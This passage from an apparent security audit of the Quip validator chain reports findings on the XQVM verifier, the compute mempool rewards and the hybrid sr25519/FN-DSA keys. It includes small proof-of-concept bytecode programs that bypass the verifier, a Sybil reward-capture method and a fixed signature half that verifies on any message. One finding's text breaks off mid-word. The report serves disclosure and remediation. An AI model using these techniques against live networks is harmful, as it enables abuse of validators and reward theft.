`submit_solution` is always charged at the configured maxima of 5,000 nodes, 50,000 edges and 20 solutions ([lib.rs:653-669](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L653-669), [mod.rs:596-598](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L596-598)). The generated formula drops the node term ([benchmark\_weights.rs:156](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/benchmark_weights.rs#L156)), but since the charge always uses the maxima, the bigger gap is the layout of the benchmark graph.

Scoring looks up both endpoints of every edge in a `BTreeMap` of node positions, once per submitted solution ([validation.rs:49](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/quantum-validation/src/validation.rs#L49), [energy.rs:66-71](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/quantum-validation/src/energy.rs#L66-71)). At the maxima that is about 2 million lookups per call.

The benchmark builds its graph as a ring, so consecutive lookups hit neighbouring entries that are already in cache ([benchmarking.rs:89-93](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/benchmarking.rs#L89-93)). Proposal validation accepts any edge whose endpoints are known nodes ([validation.rs:62-69](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/quantum-validation/src/validation.rs#L62-69)), so a proposer can use scattered node IDs and random endpoints instead.

With that graph, the same lookups land at random places in the map. A maximal submission then takes about 1.5 times as long as on the ring layout, against a charge of about 87 ms.

Each submission is admitted at its full 5 million step VM allowance and refunded to that charge after it runs ([lib.rs:663-667](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L663-667)), so a block holds at most 14 of them.

#### Impact (Low)

A block of 14 worst-case submissions is charged about 1.2 s but really takes about 1.8 s, so these calls pay roughly two thirds of their real cost. The undercharge cannot stretch a block to the 4 s authoring window or the 6 s slot, so it cannot cause skipped slots.

#### Mitigation

- Resolve each edge's endpoint positions once per submission, then score every solution against that flat index, so the per-solution map lookups disappear.
- Rerun the `submit_solution` benchmarks on a worst-case layout with scattered node IDs and random edges, and charge an upper bound on the result rather than the generated formula. The generated formula is a best-fit line, so it can fall below the measured cost even at the maxima; `submit_proof` already avoids this with a hand-calibrated model that keeps at least a 15% margin over every measured maximum ([weights.rs:26-42](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-pow/src/weights.rs#L26-42)).

<a id="w1-011"></a>

### W1-011: Instruction Next Lexical Pairing Closes Wrong Frame

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `011-instruction-next-lexical-pairing-closes-wrong-frame.md` |

**Report heading.** Jumping into a loop lets XQVM programs slip past the verifier

#### Summary

The XQVM verifier matches each loop's closing instruction to a loop by its position in the code, while the VM closes whichever loop is open at runtime. A program that jumps into a loop therefore passes verification and then fails with faults the verifier is meant to rule out. The VM still stops these programs cleanly, so this is safe, but the verifier's guarantee does not hold.

#### Description

`store_program` accepts bytecode from any signed account and admits it only if `xqvm::verifier::verify` passes ([lib.rs#L506-555](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L506-555)). `execute` later runs stored programs without verifying them again ([lib.rs#L637-712](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L637-712)). The pallet states what this buys: an accepted program "cannot fail `execute` for a reason the verifier covers" ([lib.rs#L480-485](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L480-485)).

The verifier and the VM disagree about loops. The verifier pairs each `NEXT` with the most recent `RANGE` or `ITER` in code order and gives it a back-edge to that loop's body only ([bytecode.rs#L471-L481](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L471-L481)). The VM advances whichever frame is on top of its loop stack and returns to the body recorded when that loop actually started ([vm.rs#L1197-L1239](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L1197-L1239), [vm.rs#L788-L794](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L788-L794)).

Jumps make the two disagree. A jump only needs an existing label, so it can land inside another loop's body ([scan.rs#L109-L121](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/verifier/scan.rs#L109-L121), [bytecode.rs#L515-L519](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L515-L519)). If a program jumps past an inner `RANGE` to the `TARGET` before that loop's `NEXT`, the `NEXT` closes the outer loop at runtime and sends execution back to the outer body, along an edge the verifier's graph does not contain.

The loop-balance check does not catch this. It only fires when both a loop's entry depth and its exit depth are known, and a loop whose own `NEXT` the verifier cannot reach keeps an exit of `Top` ([bytecode.rs#L386-L395](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L386-L395), [bytecode.rs#L607-L615](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L607-L615)). The register checks and the join-point check skip unreachable blocks in the same way ([uninit.rs#L110-L156](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/uninit.rs#L110-L156), [register.rs#L171-L173](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L171-L173), [bytecode.rs#L627-L628](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L627-L628)).

```rust
if let (DepthValue::Known(e), DepthValue::Known(x)) = (&entry, &exit)
    && e != x
{
    return Err(VerifierError::LoopStackImbalance {
```

The same trick defeats the register checks. A loop body that reads a register, clears it with `DROP` and then jumps to the inner `NEXT` passes verification, because the verifier never sees the path back to the read. The second lap reads the cleared register, and the VM reports a type mismatch instead of the `UnsetRegister` fault the XQVM specification assigns to that case ([SPEC.md#L212-L222](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/spec/xqvm/SPEC.md#L212-L222), [vm.rs#L2775-L2785](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L2775-L2785)).

The gap does not need unreachable code. In the 22-byte program below, a conditional jump decides whether the inner `RANGE` runs, so both loops stay reachable and both pass the balance check with known, equal depths. At runtime the jump is always taken, so the inner `NEXT` keeps looping the outer body and every lap leaves one extra value on the stack.

```text
0x00  11 00      PUSH1 0
0x02  12 23 28   PUSH2 9000
0x05  08         RANGE          ; loop A
0x06  11 01      PUSH1 1        ; one extra value per lap
0x08  11 01      PUSH1 1        ; condition, always true
0x0A  02 00      JUMPI1 .0      ; skips the inner RANGE
0x0C  11 00      PUSH1 0
0x0E  11 01      PUSH1 1
0x10  08         RANGE          ; loop B
0x11  00         TARGET .0
0x12  07         NEXT           ; verifier: closes B, VM: closes A
0x13  10         POP
0x14  07         NEXT           ; verifier: closes A
0x15  FF         HALT
```

The run stops with `StackOverflow` at offset 0x08 once the stack holds 8,192 values, at step 40,960, far below the `MaxStepLimit` of 20,888,489 ([configs/mod.rs#L558-570](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L558-570)). With a loop count of 1 instead of 9,000, loop A ends after one lap and the `NEXT` at 0x14 fails with `NoActiveLoop`, another fault the verifier claims to exclude.

The same code ships in `xqvm` 0.5.0 ([bytecode.rs#L484-L485](https://github.com/QuipNetwork/xquad/blob/a99f7d2e8956b70453dc6d5e4c1b1705a27d9802/xqvm/src/dataflow/bytecode.rs#L484-L485), [bytecode.rs#L614](https://github.com/QuipNetwork/xquad/blob/a99f7d2e8956b70453dc6d5e4c1b1705a27d9802/xqvm/src/dataflow/bytecode.rs#L614)), which the compute mempool uses to verify job-spec transform programs at registration and to run them on every submitted solution ([xqvm.rs#L63-79](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/xqvm.rs#L63-79), [xqvm.rs#L105-165](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/xqvm.rs#L105-165)). It is unchanged on xquad `main` ([bytecode.rs#L614](https://github.com/QuipNetwork/xquad/blob/249fea52c8de5dabdb0b08fb1523442f701b5403/xqvm/src/dataflow/bytecode.rs#L614)), and the live testnet runtime (spec 119) contains the 0.4.0 verifier.

#### Impact (Low)

The chain stays safe: the VM catches every fault this causes, so only the failing call is lost and no state, funds or other users are affected. What breaks is the verifier's guarantee, because it admits programs it promises to reject.

#### Mitigation

- Reject any jump whose target lies in a different loop body than the jump itself, in either direction, so every `NEXT` closes the loop it is paired with in code ([bytecode.rs#L515-L519](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L515-L519)). A stricter balance check alone does not stop the program above.
- As defence in depth, treat a reachable loop whose exit depth is not `Known` as `LoopStackImbalance` instead of accepting it ([bytecode.rs#L607-L615](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L607-L615)).
- Report an unset read in `EQUALITY` as `UnsetRegister`, the way `require_vec_int` already does ([vm.rs#L1129-L1139](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L1129-L1139)).
- Ship the fix in both `xqvm` 0.4.0, used by `pallet-xqvm`, and 0.5.0, used by the compute mempool, with regression tests for jumps into and out of loop bodies.

<a id="w1-012"></a>

### W1-012: Zero-Work Answers Take Rewards On Orders Without An Energy Cap

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `012-zero-work-answers-take-rewards-on-orders-without-an-energy-c.md` |

**Report heading.** One Solver Can Fill Every Paid Top-N Place With Copies Of Its Own Answer

#### Summary

Orders that split their reward among the top few solvers rank accounts, not answers, and solver accounts are free. A solver can send its own answer from several accounts and fill every paid place at or below its rank. Honest solvers who found the next-best answers are pushed out and paid nothing.

#### Description

A compute order can split its reward among the best `n` solvers, equally (`TopNEqual`) or by rank (`TopNWeighted`). Quip's developer guide uses `ResolutionTopNEqual(3)` in its example order ([submit-a-job.md#L107](https://github.com/QuipNetwork/developers.quip.network/blob/bd2d2acc5e44535f3685bc8dd485772f83a47205/docs/compute/submit-a-job.md#L107)).

The ranking holds one entry per account, not one per answer ([rewards.rs#L14-26](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/rewards.rs#L14-26)):

```rust
if let Some(existing) = next
    .iter_mut()
    .find(|entry| entry.solver == candidate.solver)
{
    if candidate.energy_milli < existing.energy_milli {
        *existing = candidate;
    }
} else {
    next.push(candidate);
}

next.sort_by_key(|entry| entry.energy_milli);
next.truncate(limit);
```

Each ranked account is then paid its share ([lib.rs#L1795-1804](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/lib.rs#L1795-1804)).

Nothing stops several accounts from submitting the same answer. The only duplicate check compares a submission with the same account's earlier one ([lib.rs#L1397-1403](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/lib.rs#L1397-1403)).

Extra accounts are free, because registering a solver takes no deposit ([lib.rs#L533-556](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/lib.rs#L533-556)). The proof-of-work pallet, by contrast, reserves a deposit from every miner it registers ([lib.rs#L730-731](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-pow/src/lib.rs#L730-731)).

A solver can therefore resubmit its own answer from `n - 1` extra accounts. With the best answer, its copies fill every paid place and take the whole reward. With a weaker answer, they still push out every honest solver ranked below it.

#### Impact (Low)

On orders that split the reward, one solver can take the shares of every honest solver ranked below it, up to the whole reward, for a few transaction fees. The order then pays one solver instead of the `n` solvers it was meant to reward.

#### Mitigation

- Reserve a deposit in `register_solver` ([lib.rs#L533-556](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/lib.rs#L533-556)), as `register_miner` does, so every extra account ties up funds.
- Rank distinct answers, not accounts: refuse a paid place to an answer whose best vector matches or nearly matches one already ranked for the order, counting a full spin flip as a match.
- Binding each answer to the account that commits it first does not stop this, because every attacker account commits the same answer.

<a id="w1-013"></a>

### W1-013: Vm exec_energy clones sample before allocation charge

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `013-vm-exec-energy-clones-sample-before-allocation-charge.md` |

**Report heading.** One XQVM Call Can Hold Twice Its Memory Limit Because ENERGY Copies The Sample For Free

#### Summary

Every program the chain runs gets a memory limit, but the instruction that computes a sample's energy first makes a full copy of the sample and never counts it. A program that fills its limit with one sample and then asks for its energy makes every node that runs it hold twice the memory the chain allows, and these hidden copies add up across a block.

#### Description

Any signed account can store an XQVM program with `store_program` and run it with `execute`. Each run gets a fresh memory budget of `MaxVmMemory`, 16 MiB ([lib.rs#L675-681](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L675-681), [mod.rs#L547](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L547)).

The runtime sizes that budget as one eighth of the 128 MiB heap a node uses to run a block, so the rest of the block keeps its room ([mod.rs#L530-547](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L530-547)). A runtime test asserts that share ([mod.rs#L907-924](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L907-924)), and the pallet describes the budget as what a program "may ask the runtime to hold" ([lib.rs#L127-133](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L127-133)).

The VM keeps that bound by charging the budget before it allocates, as its specification requires ([SPEC.md#L142-144](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/spec/xqvm/SPEC.md?plain=1#L142-144)). Copying instructions follow the same rule: `INPUT`, for example, charges for its copy before making it ([vm.rs#L1582-1590](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L1582-1590)).

`ENERGY` breaks the rule. It charges CPU steps for the work, copies the whole sample, and only afterwards checks that the sample and the model have the same size ([vm.rs#L3131-3139](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L3131-3139), [model.rs#L268-274](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/model.rs#L268-274)):

```rust
self.charge_steps(pos, model_eval_steps(widen(sample_len), widen(terms)))?;
let sample_values: Vec<i64> = match self.reg(sample) {
    RegVal::Sample(s) => s.values.clone(), // full copy, never charged to the budget
    _ => unreachable!("sample register type checked above"),
};
let RegVal::Model(m) = self.reg(model) else {
    unreachable!("model register type checked above")
};
let energy = m.energy(&sample_values).map_err(at_pos(pos))?; // the size check is in here
```

The copy is not needed, because `energy` only reads the sample. xquad's own embedding guide lists `ENERGY` as an instruction that "Allocates nothing" ([admissibility.md#L151](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/docs/book/src/embedding/admissibility.md?plain=1#L151)).

A program can spend its whole budget on one sample, create an empty model and call `ENERGY`. The verifier accepts it. When it runs, the budget reads exactly 16 MiB while the node holds two 16 MiB buffers, and the call then fails the size check but is still included in the block.

One such call holds a quarter of the runtime heap instead of the eighth the runtime is sized for. The same program without `ENERGY` holds 16 MiB.

The copies also add up across a block. Every node other than the block's author re-runs the whole block in one runtime heap, and that heap reus

<a id="w1-014"></a>

### W1-014: XQVM verifier counts writes in dead code as real

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `014-xqvm-verifier-counts-writes-in-dead-code-as-real.md` |

XQVM verifier counts writes in dead code as real

#### Summary

The checker that runs when an XQVM program is uploaded treats some unreachable code as if it runs. A program can pass the check even though its only real path reads a register that was never set. The program is stored, and every run of it fails, which breaks the pallet's promise that a stored program cannot fail for a reason the checker covers.

#### Description

`store_program` runs the xqvm verifier once, at [lib.rs:529](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L529), and `execute` runs the stored bytes without checking them again ([lib.rs:662-681](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L662-681)). The pallet documents that an accepted program "cannot fail `execute` for a reason the verifier covers" ([lib.rs:482-486](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L482-486)).

The verifier's `build_cfg` starts a new basic block at every `TARGET` and after every jump. A block that ends in `HALT` gets no outgoing edge ([bytecode.rs:551](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L551)), and only the block of the last `HALT` becomes the exit ([bytecode.rs:482-490](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L482-L490)).

The CFG adds a block as a node only if it is the entry, the exit, or one end of an edge ([cfg.rs:126-138](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/cfg.rs#L126-L138)). An unreachable block that follows an unconditional jump and ends in `HALT`, and is not the exit, is therefore never a node.

The register type check and the must-init check do not use the real block boundaries. They rebuild each block's range from the sorted node list, running from one node to the next ([register.rs:211-226](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L211-L226), [uninit.rs:205-218](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/uninit.rs#L205-L218)). The missing block is merged into the range of the live block before it.

```rust
// xqvm/src/dataflow/register.rs:211-226
fn block_ranges(cfg: &Cfg<BlockId>, code_len: usize) -> Vec<(usize, usize)> {
    let mut starts: Vec<BlockId> = cfg.nodes().to_vec();
    starts.sort_unstable();
    starts
        .iter()
        .enumerate()
        .map(|(i, &s)| {
            let end = starts.get(i + 1).copied().unwrap_or(code_len);
            (s, end)
        })
        .collect()
}
```

Both checks then apply the dead block's register writes to the live block's output. That output flows along the live jump into the target block, so a read there passes as if the register had been written. A dead `INPUT` is the strongest case, because it writes the "any type" state that satisfies every type requirement ([reg\_type.rs:277](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/verifier/reg_type.rs#L277)).

For example, the 12-byte program `01 00 0B 05 FF 00 0A 05 10 01 00 FF` passes `verify`:

```
0x00  JUMP1 .0    ; jump to the TARGET at 0x05
0x02  STOW r5     ; dead, never runs
0x04  HALT        ; dead block ends here, so it gets no edge and no node
0x05  TARGET .0
0x06  LOAD r5     ; verifier: r5 is Int. VM: r5 is unset
0x08  POP
0x09  JUMP1 .0
0x0B  HALT        ; exit, so the dead block is not chosen as the exit
```

At runtime the VM finds `r5` unset and returns `UnsetRegister { pos: 6, reg: 5 }`, which the pallet reports as `VmUnsetRegister`. Without the dead `STOW`, `verify` rejects the program with `ReadUnsetRegister`, as it should.

The merge also works in reverse: a valid program with an unset read inside dead code is rejected. Both directions contradict the verifier spec, which says dead code after unconditional jumps is skipped ([VERIFIER.md:136-137](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/spec/xqvm/VERIFIER.md#L136-L137)). The existing dead-code tests only cover a dead block that falls through into a `TARGET`. That block gets an edge, so it is skipped correctly.

The VM checks every register access itself, so a wrongly approved program stops with a clean error. The same code ships unchanged in `xqvm` 0.5.0, which the compute mempool uses to verify transform programs when a job spec is registered ([xqvm.rs:75](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/xqvm.rs#L75), [mod.rs:732](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/mod.rs#L732)).

#### Impact (Low)

The verifier approves programs it should reject, so a stored program can fail on every run with `VmUnsetRegister` or `VmRegisterType`, and some valid programs are wrongly rejected. No funds are at risk, because the VM checks every register access and stops with an error.

#### Mitigation

- Build the block ranges for both register checks from the leader set that `build_cfg` already computes, for example by returning it in `CfgContext` and sharing one helper. Alternatively, add every leader as a CFG node, so that unreachable blocks are skipped by the existing `top` check.
- Add regression tests for an unreachable block that ends in `HALT` after an unconditional jump, covering both the false accept and the false reject. Ship the fix in both `xqvm` 0.4.x (`pallet-xqvm`) and 0.5.x (compute mempool).

<a id="w2-001"></a>

### W2-001: insert-hybrid-key Leaks the Validator Mnemonic

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-2 (pqhybridsign integration), 2026-11-11 |
| Export file | `001-insert-hybrid-key-leaks-the-validator-mnemonic.md` |

insert-hybrid-key Leaks the Validator Mnemonic

#### Summary

The node's key insertion command takes the validator's secret mnemonic only on the command line or from a file, and it prints the full mnemonic to the error output whenever the input has a stray character.

#### Description

The `insert-hybrid-key` subcommand requires the secret URI, usually the BIP39 mnemonic, as a mandatory `--suri` argument ([insert\_hybrid\_key.rs:48-49](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L48-49)).

Unlike the stock `key insert` command, it has no hidden prompt fallback ([utils.rs:42-55](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/cli/src/commands/utils.rs#L42-L55)). The only alternative to a literal secret on the command line is a file path. A literal value is visible to other local users through the process list, and it is kept in shell history and audit logs.

When the SURI fails to parse, the command puts the full parser error into its own error message with `{e:?}` ([insert\_hybrid\_key.rs:91-93](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L91-93)). For any character outside `[A-Za-z0-9 ]`, the parser copies the entire raw input into that error ([address\_uri.rs:91-98](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/address_uri.rs#L91-L98)).

Examples are a UTF-8 BOM, a line break in a multi-line file, or a quote mark. The process then prints the full mnemonic to stderr, which often ends up in journald, Docker or CI logs.

#### Impact (Low)

A leaked mnemonic gives full control of the operator's validator identity, funds and roles. However, exploitation requires an operator mistake plus access to the host's process list or logs, so the likelihood and overall severity is low.

#### Mitigation

- Make `--suri` an `Option<String>` and fall back to a hidden `rpassword` prompt when it is omitted, matching the stock `key insert` command.
- Replace the `{e:?}` formatting at [insert\_hybrid\_key.rs:91-93](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L91-93) and [L100-102](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/node/src/insert_hybrid_key.rs#L100-102) with a fixed "invalid SURI" message, so that no part of the input reaches stderr.

<a id="w2-002"></a>

### W2-002: Hybrid keys accept an empty sr25519 half, so a signature passes with only its FN-DSA half real

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-2 (pqhybridsign integration), 2026-11-11 |
| Export file | `002-hybrid-keys-accept-an-empty-sr25519-half-so-a-signature-pass.md` |

Hybrid keys accept an empty sr25519 half, so a signature passes with only its FN-DSA half real

#### Summary

Quip's hybrid keys are meant to stay safe as long as either of their two halves is unbroken. The chain accepts an all-zero sr25519 half, which has no secret key and for which one fixed public signature verifies on every message. Anyone can therefore create an account or session key whose signatures pass with only the FN-DSA half genuine, although the only key this weakens is the creator's own.

#### Description

An H4 public key is a 32-byte sr25519 key followed by an FN-DSA-512 key. A signature is accepted when both halves verify over the same message ([composite\_delta.rs:161-193](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/composite_delta.rs#L161-193)).

The only check on the sr25519 half is that its 32 bytes decode to a curve point ([sr25519\_fndsa512.rs:37-39](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto-core/src/suite/sr25519_fndsa512.rs#L37-L39)). The library's sr25519 verifier applies the same check ([sr25519.rs:74-83](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/classical/sr25519.rs#L74-83)).

```rust
fn classical_public_is_valid(bytes: &[u8]) -> bool {
    schnorrkel::PublicKey::from_bytes(bytes).is_ok()
}
```

Thirty-two zero bytes decode to the identity point, which has no secret key. Schnorr verification recomputes `R' = s·B - k·A`. With `A` as the identity and `s = 0`, `R'` is the identity for every challenge `k`. So the fixed 64-byte half `00×63 ‖ 0x80`, where `0x80` is schnorrkel's marker bit, verifies on every message.

An attacker pairs this half with its own FN-DSA key and signs each message with FN-DSA as usual. The combined signature passes [Pair::verify](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto/src/substrate/signature.rs#L587-L596). The runtime then dispatches transactions from the derived account, and `Session::set_keys` accepts such a key along with its proof of possession.

The H2 GRANDPA suite has the same gap: it accepts small-order ed25519 keys ([ed25519\_fndsa512.rs:38-43](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto-core/src/suite/ed25519_fndsa512.rs#L38-L43)). The library's design document describes that ed25519 forgery, but only as a difference from strict verifiers ([DESIGN.md:171-177](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/DESIGN.md#L171-177)). Nothing documents the sr25519 case.

The bytes-level envelope used by the browser signer calls the library verifier directly and never reaches the key check above ([lib.rs:127-137](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/transaction-crypto-core/src/lib.rs#L127-137)). A fix placed only in that key check would leave this path accepting the empty key.

Only keys the attacker creates are affected. The account id hashes the full 929-byte key ([lib.rs:156-166](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/transaction-crypto-core/src/lib.rs#L156-166)). A session key's proof of possession is bound to the account that registers it. So no honest key or account can be reached this way.

#### Impact (Low)

Anyone can create keys whose signatures pass with only one of the two halves genuine, which breaks the hybrid guarantee the scope requires. The only key weakened is the creator's own, so no funds, accounts or consensus belonging to anyone else are affected.

#### Mitigation

- Reject the identity point in pqhybridsign's `Sr25519::verify` ([sr25519.rs:74-83](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/classical/sr25519.rs#L74-83)) as well as in the key check, so the runtime, session keys and the browser envelope all refuse it. Ristretto has only one encoding for the identity, so a byte comparison is enough:

```diff
 fn classical_public_is_valid(bytes: &[u8]) -> bool {
-    schnorrkel::PublicKey::from_bytes(bytes).is_ok()
+    bytes != [0u8; 32] && schnorrkel::PublicKey::from_bytes(bytes).is_ok()
 }
```

- Reject small-order points in `Ed25519::verify` and in the H2 key check, using the `mul_by_cofactor().is_identity()` test the library already applies in its ed25519 VRF ([ed25519.rs:509-511](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/classical/ed25519.rs#L509-511)).
- Ship the change as a node release together with the runtime upgrade, because BABE and GRANDPA signatures are also verified natively in the node.

<a id="w2-003"></a>

### W2-003: H4 keys created with a `//` derivation path lose their post-quantum protection

| Field | Value |
|---|---|
| Severity | Low |
